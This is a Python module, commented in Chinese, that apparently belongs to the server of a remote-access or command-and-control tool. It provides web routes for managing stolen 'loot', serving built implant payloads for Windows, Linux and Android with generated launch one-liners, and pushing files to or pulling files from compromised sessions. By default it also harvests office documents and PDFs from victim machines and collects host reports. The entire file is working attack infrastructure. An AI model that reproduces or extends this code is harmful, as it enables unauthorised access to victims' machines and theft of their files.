# -*- coding: utf-8 -*-
"""文件与任务路由：loot / payloads / share / ls / pull / push / grab / collect。"""
import base64
import hashlib
import hmac
import io
import ipaddress
import json
import os
import re
import select
import shutil
import socket
import struct
import threading
import time
import urllib.parse
import zipfile

from ...common import codec
from ...common.protocol import MSG_STREAM, envelope, now_ms
from .common import (BodyError, SERVER_DIR, _classify_payload, _confine,
                     _ct_eq, _int, _jsonable, _local_ips, _payload_sizes,
                     _tag8, _txt, _v2_caps_for, _v2_command_groups, _v2_commands)


class FileRoutesMixin:
    def _route_files(self, h, method, path, qs):
        if path == "/api/loot":
            return self._route_loot_list(h)
        if path.startswith("/api/loot/"):
            return self._route_loot_item(h, method, path, qs)
        if path == "/api/ls" and method == "POST":
            body = h._body()
            if not body.get("session"):
                return h._send(400, {"error": "缺少 session"})
            return self._ls(h, body)
        if path.startswith("/api/payloads/"):
            return self._route_payload_item(h, method, path, qs)
        if path == "/api/payloads":
            return self._route_payload_list(h)
        if path == "/api/share" and method == "POST":
            return self._route_share(h)
        if path in ("/api/pull", "/api/push", "/api/grab", "/api/collect") and method == "POST":
            return self._route_transfer(h, path)
        return None

    def _route_loot_list(self, h):
        from .. import transfer
        return h._send(200, {"loot": transfer.list_loot(self.server)})

    def _route_loot_item(self, h, method, path, qs):
        srv = self.server
        name = urllib.parse.unquote(path[len("/api/loot/"):])
        from .. import transfer
        try:
            fp = transfer.loot_path(srv, name)
        except transfer.TransferError as exc:
            return h._send(404, {"error": str(exc)})

        if method == "DELETE":
            # 文件可能已被另一个操作员/清理脚本删掉，或正被下载占用
            # （Windows 上会 PermissionError）。删失败不该变成 500
            # 操作员看到的是「点删除没反应，还弹个红字」，而实际状态
            # 是「本来就没有了」。
            try:
                if os.path.isdir(fp):
                    import shutil
                    shutil.rmtree(fp, ignore_errors=True)
                else:
                    os.remove(fp)
            except FileNotFoundError:
                pass
            except OSError as exc:
                return h._send(400, {"error": "删除失败: %s" % exc})
            return h._send(200, {"ok": True})

        if os.path.isdir(fp) or (qs.get("zip") or ["0"])[0] in ("1", "true"):
            # 目录 / 显式要 zip：内存里打一个包再吐出去，不落临时文件
            import io
            import zipfile
            buf = io.BytesIO()
            with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
                if os.path.isdir(fp):
                    for root, _dirs, files in os.walk(fp):
                        for f in files:
                            full = os.path.join(root, f)
                            rel = os.path.relpath(full, fp)
                            zf.write(full, rel.replace(os.sep, "/"))
                else:
                    zf.write(fp, os.path.basename(fp))
            blob = buf.getvalue()
            fname = os.path.basename(fp.rstrip("\\/")) + ".zip"
            return h._stream(blob, fname)
        else:
            # 单文件下载走流式，理由同 /dl/：loot 包可能很大。
            if not os.path.isfile(fp):
                return h._send(404, {"error": "文件不存在"})
            return h._stream_path(fp, os.path.basename(fp))

    def _route_payload_item(self, h, method, path, qs):
        pdir = os.path.join(os.path.dirname(self.cfg.path), "payloads")
        name = os.path.basename(urllib.parse.unquote(path[len("/api/payloads/"):]))
        fp = os.path.join(pdir, name)
        # ?purge=1：只删不传。
        #
        # 前端下载改成 fetch + Blob 之后，字节已经在页面里拿到了，
        # 此时它只需要「通知服务器删副本」。如果还复用带 body 的下载
        # 接口，就会把整份产物再传一遍（白耗一遍带宽），而且第二次
        # 传输失败还会被误判成「下载失败」。所以拆出一个纯删除动作。
        #
        # 与 ?delete=1 的区别：
        #   ?purge=1   现在就删（前端已确认拿到字节）
        #   ?delete=1  传完字节后按 grace 排期删（兼容旧的 <a download> 用法）
        if (qs.get("purge") or ["0"])[0] in ("1", "true", "yes"):
            if not name or not os.path.isfile(fp):
                return h._send(404, {"error": "载荷不存在: %s" % name})
            self.cancel_delete(fp)
            try:
                os.remove(fp)
            except OSError as exc:
                return h._send(500, {"error": "删除失败: %s" % exc})
            return h._send(200, {"deleted": name})
        if not name or not os.path.isfile(fp):
            return h._send(404, {"error": "载荷不存在: %s" % name})
        ok = h._stream_path(fp, name)
        # ?delete=1：取走后在宽限期结束时删掉服务端副本。
        # 语义是「服务器只当构建机，产物不该长期留盘」。
        #
        # 不能写完 socket 立刻删。迅雷/IDM 这类下载器接管 <a download>
        # 后会自己再发一次甚至多次分段请求，首次响应写完就 unlink 的话
        # 那一轮撞 404，而服务器上文件已经没了。
        # 所以只安排删除，真正 unlink 交给 schedule_delete 的定时器，
        # 宽限期内再被取一次就重置倒计时。
        # 删的是磁盘副本，不影响 build 记录：植入体连回时校验
        # (server_pub, build_token)，与磁盘文件无关。
        #
        # ok=False 表示客户端中途断了，字节没送达。此时不排期删除：
        # 操作员手上没有产物，服务端还把它删了就是凭空消失。
        if ok and (qs.get("delete") or ["0"])[0] in ("1", "true", "yes"):
            # 夹到 5..3600 秒。裸 int() 对 ?grace=abc 会抛 ValueError
            # 冒到 dispatch 变成 500（而这是操作员手输的参数，不是
            # 服务端错误）；负数和 0 会让定时器立刻触发，等价于
            # 「文件刚发完就被删」。
            delay = _int((qs.get("grace") or ["120"])[0], 120, 5, 3600)
            self.schedule_delete(fp, delay)
        else:
            # 不带 delete 的请求说明有人还想保留它（例如列表里点下载），
            # 顺手撤掉之前排的删除任务，避免「我明明点了下载却还是没了」。
            self.cancel_delete(fp)
        return

    def _route_payload_list(self, h):
        pdir = os.path.join(os.path.dirname(self.cfg.path), "payloads")
        items = []
        if os.path.isdir(pdir):
            for n in sorted(os.listdir(pdir)):
                fp = os.path.join(pdir, n)
                if not os.path.isfile(fp):
                    continue
                # 操作员上传的文件（up_ 前缀）保留原扩展名，可能不是
                # exe/pyz/apk，但既然是他自己选的载荷，就该出现在列表里。
                if not (n.lower().endswith((".exe", ".py", ".apk"))
                        or n.lower().startswith("up_")):
                    continue
                st = os.stat(fp)
                meta = _classify_payload(n, st.st_size)
                # st_mtime 是 float，某些文件系统（FAT32 / 网络盘 /
                # 时间戳被写坏的产物）会返回 inf 或 NaN，int() 直接
                # 抛 OverflowError / ValueError，整个 /api/payloads
                # 变 500，下拉框空白。夹到合理区间兜住。
                mt = st.st_mtime
                if not (mt == mt) or mt in (float("inf"), float("-inf")):
                    mt = 0
                items.append({"name": n, "path": fp, "size": st.st_size,
                              "mtime": int(mt), **meta})
        # 排序：可用的在前，同组内新的在前，操作员打开下拉第一眼
        # 就该看到「能直接用的那几个」，而不是测试残留。
        items.sort(key=lambda x: (x["junk"], -x["mtime"]))
        return h._send(200, {"payloads": items, "dir": pdir})

    def _route_share(self, h):
        body = h._body()
        name = body.get("name") or ""
        if not name:
            return h._send(400, {"error": "缺少 name"})
        base = os.path.join(os.path.dirname(self.cfg.path), "payloads")
        fp = os.path.join(base, os.path.basename(name))
        if not os.path.isfile(fp):
            # 允许只传主干名（yj_win_ol），自动补后缀。
            # 构建响应里 name 是不带后缀的，操作员拿它来换链接是
            # 最自然的用法；只认全名会回一个看起来像「文件没了」的
            # 404，实际只是少打了 .exe。
            for ext in (".exe", ".py", ".apk", ".dll", ".bin"):
                cand = os.path.join(base, os.path.basename(name) + ext)
                if os.path.isfile(cand):
                    fp = cand
                    name = os.path.basename(cand)
                    break
        if not os.path.isfile(fp):
            return h._send(404, {"error": "产物不存在: %s" % name})
        # 按后缀判形态。原来只区分 .py / 其他，APK 会被当成 Windows
        # 产物、套上 powershell 一行命令，在安卓上完全不可执行。
        low = name.lower()
        if low.endswith(".apk"):
            kind = "android"
        elif low.endswith(".py"):
            kind = "linux"
        else:
            kind = "windows"
        res = {"name": name, "size": os.path.getsize(fp)}
        res.update(self._attach_oneliner(h, {"path": fp}, kind))
        return h._send(200, _jsonable(res))

    def _route_transfer(self, h, path):
        srv = self.server
        if path == "/api/pull":
            body = h._body()
            if not body.get("session") or not body.get("path"):
                return h._send(400, {"error": "缺少 session / path"})
            from .. import transfer
            try:
                r = transfer.fetch_remote(srv, body["session"], body["path"],
                                          name=body.get("name") or None,
                                          timeout=_int(body.get("timeout"), 180, 5, 3600))
            except transfer.TransferError as exc:
                return h._send(400, {"error": str(exc)})
            return h._send(200, _jsonable(r))
        if path == "/api/push":
            body = h._body()
            if not body.get("session") or not body.get("remote"):
                return h._send(400, {"error": "缺少 session / remote"})
            from .. import transfer
            try:
                r = transfer.push_local(srv, body["session"],
                                        body.get("local") or "",
                                        body["remote"],
                                        timeout=_int(body.get("timeout"), 180, 5, 3600))
            except transfer.TransferError as exc:
                return h._send(400, {"error": str(exc)})
            return h._send(200, _jsonable(r))
        if path == "/api/grab":
            body = h._body()
            if not body.get("session"):
                return h._send(400, {"error": "缺少 session"})
            from .. import transfer
            try:
                r = self._grab_dispatch(srv, body)
            except transfer.TransferError as exc:
                return h._send(400, {"error": str(exc)})
            return h._send(200, _jsonable(r))
        if path == "/api/collect":
            body = h._body()
            if not body.get("session"):
                return h._send(400, {"error": "缺少 session"})
            from .. import transfer
            try:
                r = transfer.collect_report(
                    srv, body["session"],
                    scope=body.get("scope") or "basic",
                    timeout=_int(body.get("timeout"), 300, 5, 3600),
                    save=bool(body.get("save", True)))
            except transfer.TransferError as exc:
                return h._send(400, {"error": str(exc)})
            return h._send(200, _jsonable(r))
        return None

    @staticmethod
    def _grab_dispatch(srv, body):
        from .. import transfer
        sess = srv.registry.get(body["session"])
        meta = (sess.meta or {}) if sess is not None else {}
        lang = str(meta.get("lang") or meta.get("track") or "").lower()
        is_android = lang in ("java", "apk", "android") or (
            sess is not None and str(sess.os or "").lower().startswith("android"))
        if is_android:
            path = body.get("root") or body.get("path") or ""
            if not path:
                raise transfer.TransferError("Android 打包需要 root/path 参数")
            return transfer.grab_android(
                srv, body["session"], path,
                timeout=_int(body.get("timeout"), 600, 5, 3600))
        return transfer.grab_and_pull(
            srv, body["session"],
            body.get("patterns") or "*.docx;*.xlsx;*.pdf",
            root=body.get("root") or "",
            max_mb=_int(body.get("max_mb"), 50, 1, 2048),
            timeout=_int(body.get("timeout"), 600, 5, 3600))
